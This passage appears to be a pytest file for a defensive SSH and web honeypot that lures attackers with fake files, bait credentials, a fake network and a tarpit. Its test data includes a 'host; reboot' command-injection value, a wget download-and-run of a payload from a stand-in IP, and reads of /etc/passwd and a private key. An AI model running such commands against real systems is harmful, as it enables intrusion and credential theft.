        assert out["traps_ssh_target"] == "honey.example.org:2222" and out["traps_ai_stop_text"] == "stop now" and calls[-1][2] is False
        with pytest.raises(HTTPException):
            put(traps_ssh_target="host; reboot")
        with session_scope() as db:
            b = traps.ensure(db, "honeypot")
            assert "honey.example.org" in traps.env_file(b, all_settings(db), b.username)
    finally:
        put(traps_ssh_target="", traps_ai_stop_text="", honeypot_ssh_ai=True)


# --------------------------------------------------------------------------- keeping attackers busy (honeyworld.py)


def world(**on):
    from novashield import honeyworld

    clock = [100.0]
    b = traps.Bait(1, "honeypot", None, "", "abcdefg", "ops_abcdefg", "pw123", "seed-w")
    v = honeyshell.Visitor(0)
    opts = honeyworld.Options(**{"questions": False, **on})
    return honeyshell.Shell(b, v, DEFAULTS, "srv", ssh_honeypot.answer, True, clock=lambda: clock[0], opts=opts), v


def test_everything_is_off_by_default():
    from novashield import honeyworld

    o = honeyworld.options(DEFAULTS)
    assert o.questions and not o.world
    for k in ("honeypot_ssh_endless", "honeypot_ssh_typos", "honeypot_ssh_slow", "honeypot_ssh_network", "honeypot_ssh_downloads",
              "honeypot_tarpit", "traps_web_slow", "honeypot_ssh_shell"):
        assert DEFAULTS[k] is False, k
    sh, _ = world()
    assert sh.listing("/home") == [] or sh.listing("/home") is not None
    assert "'nmap' not found" in sh.run("nmap 10.20.0.0/24")[0] and "Connection timed out" in sh.run("wget http://198.51.100.9/a")[0]
    assert "unable to resolve host address" in sh.run("wget http://x.example/a")[0]  # no network: names do not resolve either


def test_endless_file_system():
    from novashield import honeyworld

    sh, v = world(endless=True)
    path, seen = "/srv", set()
    for depth in range(60):  # always one more level, always the same answer for the same path
        dirs = [d for d in sh.run(f"ls {path}")[0].split("\n") if sh.listing(f"{path}/{d}") is not None]
        assert dirs and sh.run(f"ls {path}")[0] == sh.run(f"ls {path}")[0]
        path = f"{path}/{dirs[depth % len(dirs)]}"
        seen.add(path)
    files = [f for f in sh.listing(path) if sh.read(f"{path}/{f}") is not None]
    assert files and all(sh.read(f"{path}/{f}") == sh.read(f"{path}/{f}") for f in files)
    users = sh.run("ls /home")[0].split("\n")
    assert len(users) == 7 and all(f"/home/{u}:" in sh.run("cat /etc/passwd")[0] for u in users)  # six generated, and ubuntu
    assert "BEGIN OPENSSH PRIVATE KEY" in sh.run(f"cat /home/{users[0]}/.ssh/id_rsa.bak")[0]
    everything = sh._walk("/srv", 3000)
    cfg = next(p for p in everything if p.rsplit("/", 1)[-1] in ("config.yml", ".env", "credentials.txt"))
    assert sh.bait.password in sh.run(f"cat {cfg}")[0]  # the honeypot's bait: tried anywhere, it is an alarm
    assert sh.listing("/srv/not-there") is None and "No such file" in sh.run("cat /srv/nope/x")[0]
    assert len(sh.run("find / -name '*.env'")[0]) <= honeyshell.OUT_MAX and "search interrupted" in sh.run("find /srv")[0]
    assert "unexpected end of file" in sh.run("tar xzf " + next(p for p in everything if p.endswith(".tar.gz")))[0]
    assert honeyworld.is_dir("seed-w", "/srv/" + "x/" * 200, {}) is False


def test_typos_make_it_send_the_command_again():
    sh, v = world(typos=True)
    outs = [sh.run("uname -a") for _ in range(40)]
    wrong = [o for o, _, _ in outs if "not found" in o]
    assert wrong and len(wrong) < 40 and v.said["typos"] == len(wrong) and any(o.startswith("Linux ") for o, _, _ in outs)
    assert all(re.match(r"(-bash: |Command ')\w+", o) and "uname:" not in o and "'uname'" not in o.split("\n")[0] for o in wrong)
    streak = 0
    for o, _, _ in outs:  # never more than twice in a row for the same line - it should look like bad luck
        streak = streak + 1 if "not found" in o else 0
        assert streak <= 2
    for _ in range(20):
        out, _, _ = sh.run("cat /etc/hosts")
        cmd, _, arg = sh.echo.partition(" ")
        assert (cmd == "cat" and arg.startswith("/etc/")) or (arg == "/etc/hosts" and f"{cmd}" in out)  # the echo is what was answered
    for _ in range(30):
        out, _, _ = sh.run("session-verify 12")
        assert "not found" not in out  # the questions stay readable


def test_slow_and_broken():
    sh, v = world(slow=True)
    res = [sh.run("ls /root") for _ in range(200)]
    broken = [o for o, _, _ in res if "handover.txt" not in o]
    assert 5 <= len(broken) <= 60 and all(w >= 0.4 for _, w, _ in res)  # mostly works, sometimes not: worth another try
    assert all(any(t.split("{")[0][:12] in o for t in honeyworld_transient()) for o in broken)
    assert all("verified" in sh.run(f"session-verify {v.answer}")[0] or "wrong" in sh.run("session-verify x")[0] for _ in range(20))


def honeyworld_transient():
    from novashield import honeyworld

    return honeyworld.TRANSIENT


def test_fake_network_and_downloads():
    sh, v = world(network=True, downloads=True)
    from novashield import honeyworld

    net = honeyworld.net(sh.seed)
    hosts_ = sh.run("cat /etc/hosts")[0]
    assert hosts_.count("corp.internal") >= 12
    scan, wait, _ = sh.run(f"nmap -sV {net}.0.0/24")
    assert "open  ssh" in scan and wait > 4
    page, _, _ = sh.run(f"curl -s http://{net}.0.9/")
    nxt = re.search(net.replace(".", r"\.") + r"\.(\d+)\.0/24", page).group(1)
    assert "Nmap scan report" in sh.run(f"nmap {net}.{nxt}.0/24")[0]  # every internal page reveals one more subnet
    assert sh.run("hostname -I")[0].split()[0] in sh.run("ip a")[0] and sh.run("hostname -I")[0].startswith(net + ".0.")
    app = traps.names(sh.bait)["app"]
    assert f"/usr/local/bin/{app}-restore" in sh.run("sudo -l")[0]
    for part in range(1, 4):
        assert f"--part {part + 1}" in sh.run(f"sudo /usr/local/bin/{app}-restore --part {part}")[0]
    assert "saved" in sh.run("wget -O /tmp/m http://203.0.113.9/m.arm7")[0]
    runs = [sh.run("/tmp/m")[0] for _ in range(4)]
    assert len(set(runs)) >= 3 and not any("command not found" in r for r in runs if "fork" not in r and "Killed" not in r)
    assert "ELF" in sh.run("file /tmp/m")[0]
    assert v.busy > 20 and v.said["restore"] == 3 and v.said["download_runs"] == 4


def test_tarpit_keeps_bots_waiting(monkeypatch, sent):
    import asyncio

    from novashield import honeypot

    monkeypatch.setattr(honeypot, "TARPIT_EVERY_S", 0.05)
    monkeypatch.setattr(honeypot, "record", lambda *a, **k: None)

    async def scenario():
        port = _free_port()
        honeypot.set_tarpit(True)
        try:
            await honeypot.reconfigure([port])
            r, w = await asyncio.open_connection("127.0.0.1", port)
            w.write(b"GET / HTTP/1.0\r\n\r\n")
            lines = [await asyncio.wait_for(r.readline(), 5) for _ in range(3)]
            assert all(x.endswith(b"\r\n") and not x.startswith(b"SSH-") for x in lines)
            assert honeypot._tarpit["active"] == 1
            w.close()
            for _ in range(100):
                if honeypot._tarpit["active"] == 0:
                    break
                await asyncio.sleep(0.05)
            assert honeypot._tarpit["active"] == 0
            honeypot.set_tarpit(False)
            r, w = await asyncio.open_connection("127.0.0.1", port)
            w.write(b"x")
            assert await asyncio.wait_for(r.read(), 6) == b""  # closed as before
        finally:
            honeypot.set_tarpit(False)
            await honeypot.reconfigure([])

    asyncio.run(scenario())


def test_typos_show_on_the_terminal(sent, monkeypatch):
    """With typos on, what the screen shows is the line as the shell 'heard' it."""
    import asyncio

    import asyncssh

    from novashield import honeyworld

    import random

    class Unlucky(random.Random):
        def random(self):  # every line is "mistyped" - but never more than twice in a row
            return 0.1

    monkeypatch.setattr(ssh_honeypot, "AI_GRACE_S", 60)
    honeyshell._visitors.pop("127.0.0.1", None)
    honeyshell.visitor("127.0.0.1").rng = Unlucky(3)

    async def scenario():
        await ssh_honeypot.reconfigure(28024, shell=True, ai=False, world=honeyworld.Options(questions=False, typos=True))
        try:
            async with asyncssh.connect("127.0.0.1", port=28024, username="root", password="123456", known_hosts=None, client_keys=None,
                                        config=None, preferred_auth="password") as c:
                p = await c.create_process(term_type="xterm")
                seen = ""

                async def until_prompt(n):
                    nonlocal seen
                    while seen.count(":~# ") < n:
                        seen += await asyncio.wait_for(p.stdout.read(4096), 5)

                await until_prompt(1)
                for i in range(3):
                    p.stdin.write("uname -a\n")
                    await until_prompt(i + 2)
                p.close()
                return seen
        finally:
            await ssh_honeypot.reconfigure(0)

    seen = asyncio.run(scenario())
    bad = re.findall(r"-bash: (\w+): command not found|Command '(\w+)' not found", seen)
    assert bad, seen[-500:]
    name = next(a or b for a, b in bad)
    assert name != "uname" and f"{name} -a" in seen  # the misspelled line itself is on the screen
    assert f"Linux {ssh_honeypot.identity().hostname} " in seen  # the third time it went through
    with session_scope() as db:
        db.query(ThreatEvent).filter(ThreatEvent.ip == "127.0.0.1", ThreatEvent.kind == "ssh_honeypot").delete()


def test_slow_website_traps_configuration(host, tmp_path):
    info = {**_info("web", host), "slow": True}
    http, server = traps.nginx_conf(info)
    assert server.count("limit_rate 40;") == 2
    conf, _ = traps.apache_conf(info, str(tmp_path))
    assert "SetEnv rate-limit 1" in conf and "AddOutputFilter RATE_LIMIT .txt .html" in conf
    assert "limit_rate" not in traps.nginx_conf({**info, "slow": False})[1]


def test_the_ssh_banner_follows_the_invented_reboot(monkeypatch):
    """When the invented server has rebooted into a newer patch level, new connections meet its new OpenSSH; the listener
    stays (no port gap), the connections already open keep what they had."""
    import asyncio
    import types

    async def banner(port):
        r, w = await asyncio.open_connection("127.0.0.1", port)
        line = await asyncio.wait_for(r.readline(), 5)
        w.close()
        return line.decode().strip()

    async def scenario():
        await ssh_honeypot.reconfigure(28025, shell=False)
        try:
            before = await banner(28025)
            assert before == "SSH-2.0-" + ssh_honeypot.identity().ssh_version
            ssh_honeypot._sync_version()  # nothing rebooted: nothing changes
            assert await banner(28025) == before
            monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: types.SimpleNamespace(ssh_version="OpenSSH_9.6p1 Ubuntu-3ubuntu13.99"))
            ssh_honeypot._sync_version()
            return before, await banner(28025)
        finally:
            await ssh_honeypot.reconfigure(0)

    before, after = asyncio.run(scenario())
    assert after == "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13.99" != before



def test_the_host_key_files_are_the_keys_the_honeypot_presents():
    """/etc/ssh/ssh_host_*_key.pub hold the public keys the SSH honeypot shows in the handshake: the same fingerprint."""
    import asyncio

    import asyncssh

    from novashield import honeysys

    seen = {}

    async def handshake():
        await ssh_honeypot.reconfigure(28026, shell=False)
        try:
            for alg, kind in (("ssh-ed25519", "ed25519"), ("ecdsa-sha2-nistp256", "ecdsa"), ("rsa-sha2-256", "rsa")):
                key = await asyncssh.get_server_host_key("127.0.0.1", 28026, server_host_key_algs=[alg])
                seen[kind] = key.export_public_key().decode().split()[:2]
        finally:
            await ssh_honeypot.reconfigure(0)

    asyncio.run(handshake())
    ident = ssh_honeypot.identity()
    machine = honeysys.System(ident)
    assert set(seen) == {"ed25519", "ecdsa", "rsa"}
    for kind, (typ, blob) in seen.items():
        line = machine.read(f"/etc/ssh/ssh_host_{kind}_key.pub")
        assert line.split() == [typ, blob, f"root@{ident.hostname}"], kind


@pytest.mark.parametrize("ai", [False, True])
def test_nobody_is_logged_in_over_the_invented_reboot(monkeypatch, ai):
    """An open session ends when the machine goes down, and until it is back up nobody gets in: no session sees the old
    boot after the time the new one names as its start."""
    import asyncio
    import types

    from novashield import honeysys

    ident = honeysys.identity("reboot-session")
    monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: ident)
    monkeypatch.setattr(ssh_honeypot, "_system", lambda s, terminal: honeysys.System(ident, terminal=terminal))
    sh = shell()[0] if ai else None
    monkeypatch.setattr(ssh_honeypot, "_ai_shell", lambda s, terminal: (sh, ""))
    session = types.SimpleNamespace(sensor=None, ip="203.0.113.5", port=22, peer_port=1, commands=[], urls=[])
    monkeypatch.setattr(ssh_honeypot, "_SESSIONS", {id(None): session})

    def visit(up_for, command=None):
        ended, out = [], []
        monkeypatch.setattr(ident, "next_boot", lambda now, at=time.time() + up_for + 300: at)

        async def main():
            process = types.SimpleNamespace(command=command, get_extra_info=lambda name: None, exit=ended.append,
                                            stdin=asyncio.StreamReader(), stdout=types.SimpleNamespace(write=out.append), stderr=None)
            await asyncio.wait_for(ssh_honeypot._process(process), 20)
        begin = time.monotonic()
        asyncio.run(main())
        return ended, out, time.monotonic() - begin

    ended, out, took = visit(0.4)  # the visitor types nothing
    assert ended == [0] and out and 0.2 < took < 15
    assert visit(-200)[:2] == ([1], []) and visit(-200, "uptime -s")[:2] == ([1], [])
    assert session.commands == ["uptime -s"]  # what was tried is recorded all the same


def test_the_machine_is_down_until_it_counts_as_booted():
    from novashield import honeysys

    i = honeysys.Identity("down", now=time.time())
    begin = i._boot_at(i._period_of(i.booted) + 1)
    assert i.up_for(begin - 5) == 5 and i.up_for(begin) == 0 and i.up_for(begin + 299) == -299
    assert i.boot(begin + 299) == i.booted and i.boot(begin + 300) == begin and i.up_for(begin + 300) > honeysys.DAY


def test_the_banner_watch_wakes_at_the_invented_reboot(monkeypatch):
    import types

    now = time.time()
    monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: types.SimpleNamespace(next_boot=lambda t: now + 5))
    assert 4 < ssh_honeypot._until_reboot(60) <= 5.1
    monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: types.SimpleNamespace(next_boot=lambda t: now + 3600))
    assert ssh_honeypot._until_reboot(60) == 60
    monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: types.SimpleNamespace(next_boot=lambda t: now - 10))
    assert ssh_honeypot._until_reboot(60) == 0.05  # already due: look at once, but never spin
    monkeypatch.setattr(ssh_honeypot, "identity", lambda sensor=None: types.SimpleNamespace())
    assert ssh_honeypot._until_reboot(60) == 60
